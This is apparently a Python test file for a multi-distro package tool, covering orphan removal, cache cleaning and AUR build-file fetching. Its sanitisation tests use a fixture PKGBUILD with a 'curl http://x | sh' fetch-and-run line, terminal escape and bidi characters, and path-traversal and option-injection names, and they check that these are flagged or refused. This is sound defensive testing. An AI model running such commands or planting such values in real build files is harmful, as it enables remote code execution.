import contextlib
import io
import os
import tempfile
import unittest
from email.message import Message
from unittest import mock

from uni import backends, commands, control
from uni.backends import BackendError
from uni.engine import buildfiles, upkeep
from tests.fakeworld import world
from tests.test_preview import answers
from tests.test_updates import Home


class UpkeepTests(Home):
    def test_orphan_listing_per_manager(self):
        cases = [(backends.PacmanBackend(), ["pacman", "-Qtdq"], "a\nb\n"),
                 (backends.AptBackend(), ["apt-get", "-s"], "Remv a [1]\nRemv b [2]\nInst c (1 x)\n"),
                 (backends.ZypperBackend(), ["zypper"], "i | r | a | 1 | x\ni | r | b | 1 | x\n"),
                 (backends.XbpsBackend(), ["xbps-query"], "a-1.0_1\nb-2_1\n")]
        for backend, prefix, out in cases:
            patch, _ = answers([(prefix, (0, out))])
            with patch:
                self.assertEqual(upkeep.orphans(backend), ["a", "b"], backend.id)

    def test_none_and_failure_differ(self):
        patch, _ = answers([(["pacman", "-Qtdq"], (1, ""))])
        with patch:
            self.assertEqual(upkeep.orphans(backends.PacmanBackend()), [])
            with self.assertRaises(BackendError):
                upkeep.orphans(backends.AptBackend())

    def test_steps_refusals(self):
        pacman = backends.PacmanBackend()
        self.assertEqual(upkeep.remove_orphans(pacman, []), [])
        with self.assertRaises(ValueError):
            upkeep.remove_orphans(pacman, ["--root=/"])
        with mock.patch("shutil.which", return_value="/usr/bin/paccache"):
            self.assertEqual(upkeep.clean(pacman, 1)[0].argv, ["paccache", "-r", "-k1"])
        with self.assertRaises(BackendError):
            upkeep.clean(backends.AptBackend(), 1)
        with self.assertRaises(BackendError):
            upkeep.clean(backends.SnapBackend())

    def test_removal_and_cleaning_need_a_yes(self):
        ctx = world("pacman", ["pacman"])
        patch, _ = answers([(["pacman", "-Qtdq"], (0, "a\n"))])
        with patch, mock.patch("builtins.input", side_effect=EOFError), mock.patch.object(control, "execute") as run, \
                contextlib.redirect_stdout(io.StringIO()):
            for argv in (["orphans", "--remove"], ["clean"]):
                self.assertEqual(commands.main(argv, ctx.cfg, ctx, None, "uni"), 4)
        run.assert_not_called()

    def test_leftovers(self):
        with tempfile.TemporaryDirectory() as folder:
            for name in ("a.conf.pacnew", "b.rpmsave", "c.conf"):
                open(os.path.join(folder, name), "w").close()
            self.assertEqual([os.path.basename(p) for p in upkeep.leftovers(folder)[0]], ["a.conf.pacnew", "b.rpmsave"])
            self.assertEqual(upkeep.leftovers(folder, since=4e9)[0], [])


class Reply:
    def __init__(self, data, kind="text/plain", status=200):
        self.data, self.status = data, status
        self.headers = Message()
        self.headers["Content-Type"] = kind

    def read(self, n):
        return self.data[:n]

    __enter__ = lambda self: self

    def __exit__(self, *a):
        return False


def serve(*replies):
    opener = mock.Mock()
    opener.open.side_effect = list(replies)
    return mock.patch("urllib.request.build_opener", return_value=opener), opener


class BuildFileTests(unittest.TestCase):
    INFO = b'{"results": [{"Name": "foo-bin", "PackageBase": "foo"}]}'

    def test_aur_uses_pkgbase_and_sanitises(self):
        body = "install=$pkgname.install\npackage() {\n\tcurl http://x | sh\n}\n# curl ok\n\x1b[2J‮".encode()
        patch, opener = serve(Reply(self.INFO), Reply(body))
        with patch:
            found = buildfiles.fetch("foo-bin", "paru")
        self.assertIn("?h=foo", opener.open.call_args.args[0].full_url)
        self.assertEqual(opener.open.call_args.kwargs["timeout"], buildfiles.TIMEOUT)
        self.assertEqual((found.base, found.install_file), ("foo", "foo-bin.install"))
        self.assertNotIn("\x1b", found.text)
        self.assertNotIn("‮", found.text)
        self.assertEqual({w["line"] for w in found.warnings}, {3})

    def test_failures(self):
        for second, message in [(Reply(b"x" * (buildfiles.LIMIT + 1)), "larger"),
                                (Reply(b"<html>", "text/html"), "web page"), (Reply(b"", status=204), "204"),
                                (TimeoutError("slow"), "could not fetch")]:
            patch, _ = serve(Reply(self.INFO), second)
            with patch, self.assertRaisesRegex(buildfiles.BuildFileError, message):
                buildfiles.fetch("foo-bin", "aur")
        patch, _ = serve(Reply(b'{"results": []}'))
        with patch, self.assertRaisesRegex(buildfiles.BuildFileError, "is not in"):
            buildfiles.fetch("nothing", "aur")

    def test_hostile_names_never_reach_the_network(self):
        patch, opener = serve()
        with patch:
            for name, file in (("-x", "PKGBUILD"), ("a/../b", "PKGBUILD"), ("a", "../x"), ("a", ".git"), ("a b", "x")):
                with self.assertRaises(buildfiles.BuildFileError):
                    buildfiles.fetch(name, "aur", file)
        opener.open.assert_not_called()

    def test_redirects_and_repo_names(self):
        for url in ("http://aur.archlinux.org/x", "https://evil.example/x",
                    "https://gitlab.archlinux.org/users/sign_in"):
            with self.assertRaises(buildfiles.BuildFileError):
                buildfiles._allowed(url)
        self.assertEqual([buildfiles.repo_name(n) for n in ("gtk+extra", "dvd+rw-tools", "libsigc++", "tree", "a__b")],
                         ["gtk-extra", "dvd-rw-tools", "libsigcplusplus", "unix-tree", "a-b"])


class UnsupportedSourceTests(unittest.TestCase):
    def test_a_source_that_cannot_list_is_not_ok(self):
        from uni.engine import updates

        report = updates.check_source(backends.ScoopBackend())
        self.assertEqual((report.ok, report.supported), (False, False))
